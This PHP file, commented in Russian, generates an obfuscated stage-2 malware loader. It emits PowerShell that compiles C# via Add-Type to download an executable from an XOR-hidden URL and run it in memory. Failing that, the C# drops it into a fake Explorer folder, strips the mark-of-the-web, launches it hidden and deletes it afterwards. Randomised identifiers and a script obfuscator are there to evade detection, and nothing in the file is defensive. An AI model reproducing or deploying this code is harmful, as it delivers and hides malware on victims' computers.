<?php
/**
 * Stage-2: PS Add-Type + C# (не палевный PS DownloadFile/Start-Process).
 * Любой exe: .NET in-memory → иначе drop в Explorer + hidden start + delete.
 */

require_once __DIR__ . '/engine.php';

function cs_rand_ident(int $min = 5, int $max = 9): string {
    $chars = 'abcdefghijklmnopqrstuvwxyz';
    $n = random_int($min, $max);
    $s = $chars[random_int(0, 25)];
    for ($i = 1; $i < $n; $i++) {
        $s .= $chars[random_int(0, 25)];
    }
    return ucfirst($s);
}

function cs_int_array(string $s): string {
    $codes = [];
    for ($i = 0, $len = strlen($s); $i < $len; $i++) {
        $codes[] = ord($s[$i]);
    }
    return 'new int[]{' . implode(',', $codes) . '}';
}

/** Строка внутри C# как xor-byte[] decoder. */
function cs_embed_string(string $value, string $fn): string {
    $key = random_int(17, 240);
    $bytes = [];
    for ($i = 0, $len = strlen($value); $i < $len; $i++) {
        $bytes[] = ord($value[$i]) ^ (($key + $i) & 0xff);
    }
    $blob = implode(',', $bytes);
    return "static string {$fn}(){byte k={$key};byte[] b=new byte[]{{$blob}};"
        . "char[] c=new char[b.Length];for(int i=0;i<b.Length;i++)c[i]=(char)(b[i]^((k+i)&0xFF));return new string(c);}";
}

function payload_uses_csharp_loader(string $extension): bool {
    if (!defined('PAYLOAD_EXEC_CSHARP') || !PAYLOAD_EXEC_CSHARP) {
        return false;
    }
    return in_array(strtolower($extension), ['exe'], true);
}

function csharp_loader_source(string $class, string $method, string $userAgent, string $fileUrl, bool $fromPath = false): string {
    $fetchFn = cs_rand_ident(4, 6);
    $managedFn = cs_rand_ident(4, 6);
    $dropFn = cs_rand_ident(4, 6);
    // Короткая пауза перед Start (не 2.5–7с — из‑за этого файл «думал» 5–10 сек)
    $waitMs = random_int(40, 180);
    $cleanupMs = random_int(12000, 22000);

    $usings = "using System;\nusing System.IO;\nusing System.Reflection;\nusing System.Diagnostics;\nusing System.Threading;\n";
    $embeds = '';
    if ($fromPath) {
        // Already on disk (not under %TEMP%) — try in-memory; else start that path (no second copy).
        $runFn = cs_rand_ident(4, 6);
        $fetchBody = "static byte[] {$fetchFn}(string p){return File.ReadAllBytes(p);}"
            . "\n    static void {$runFn}(string fp){"
            . "try{File.Delete(fp+\":Zone.Identifier\");}catch{}"
            . "Thread.Sleep({$waitMs});"
            . "var si=new ProcessStartInfo(fp){WindowStyle=ProcessWindowStyle.Hidden,UseShellExecute=false,WorkingDirectory=Path.GetDirectoryName(fp)};"
            . "Process.Start(si);"
            . "string q=fp;ThreadPool.QueueUserWorkItem(_=>{try{Thread.Sleep({$cleanupMs});if(File.Exists(q))File.Delete(q);}catch{}});}";
        $entry = "public static void {$method}(string p){byte[] d={$fetchFn}(p);if({$managedFn}(d)){try{File.Delete(p);}catch{}return;}{$runFn}(p);}";
        $dropBody = '';
    } else {
        $uaFn = cs_rand_ident(4, 6);
        $urlFn = cs_rand_ident(4, 6);
        $usings .= "using System.Net;\n";
        $embeds = cs_embed_string($userAgent, $uaFn) . "\n    " . cs_embed_string($fileUrl, $urlFn);
        $fetchBody = "static byte[] {$fetchFn}(){using(var w=new WebClient()){w.Headers.Add(\"User-Agent\", {$uaFn}());return w.DownloadData({$urlFn}());}}";
        $dropBody = "static void {$dropFn}(byte[] d){"
            . "string dir=Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),\"Microsoft\",\"Windows\",\"Explorer\");"
            . "Directory.CreateDirectory(dir);"
            . "string fp=Path.Combine(dir, Guid.NewGuid().ToString(\"N\")+\".exe\");"
            . "File.WriteAllBytes(fp,d);"
            . "try{File.Delete(fp+\":Zone.Identifier\");}catch{}"
            . "Thread.Sleep({$waitMs});"
            . "var si=new ProcessStartInfo(fp){WindowStyle=ProcessWindowStyle.Hidden,UseShellExecute=false,WorkingDirectory=dir};"
            . "Process.Start(si);"
            . "string p=fp;ThreadPool.QueueUserWorkItem(_=>{try{Thread.Sleep({$cleanupMs});if(File.Exists(p))File.Delete(p);}catch{}});}"
            . "\n";
        $entry = "public static void {$method}(){byte[] d={$fetchFn}();if({$managedFn}(d))return;{$dropFn}(d);}";
    }

    return <<<CS
{$usings}
public static class {$class} {
    {$embeds}

    {$fetchBody}

    static bool {$managedFn}(byte[] d){
        try{
            Assembly a=Assembly.Load(d);
            MethodInfo ep=a.EntryPoint;
            if(ep==null)return false;
            if(ep.GetParameters().Length==0)ep.Invoke(null,null);
            else ep.Invoke(null,new object[]{new string[0]});
            return true;
        }catch{return false;}
    }

    {$dropBody}{$entry}
}
CS;
}

/** PS: Add-Type + C#. $fromPath: байты уже на диске ($p), HTTP не трогаем. */
function build_csharp_stage_ps(string $fileUrl, string $extension, string $userAgent = '', bool $fromPath = false): string {
    if ($userAgent === '') {
        $userAgent = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';
    }
    $class = cs_rand_ident(6, 10);
    $method = cs_rand_ident(4, 7);
    $src = csharp_loader_source($class, $method, $userAgent, $fileUrl, $fromPath);
    $call = $fromPath ? "[{$class}]::{$method}(\$p);" : "[{$class}]::{$method}();";

    $ps = "Add-Type -TypeDefinition @'\n"
        . $src
        . "\n'@ -Language CSharp;"
        . $call;

    if ($fromPath) {
        return $ps;
    }

    $ps = '<# session bind #>'
        . '$ErrorActionPreference="SilentlyContinue";$ProgressPreference="SilentlyContinue";'
        . $ps;
    return ps_obfuscate_script($ps);
}
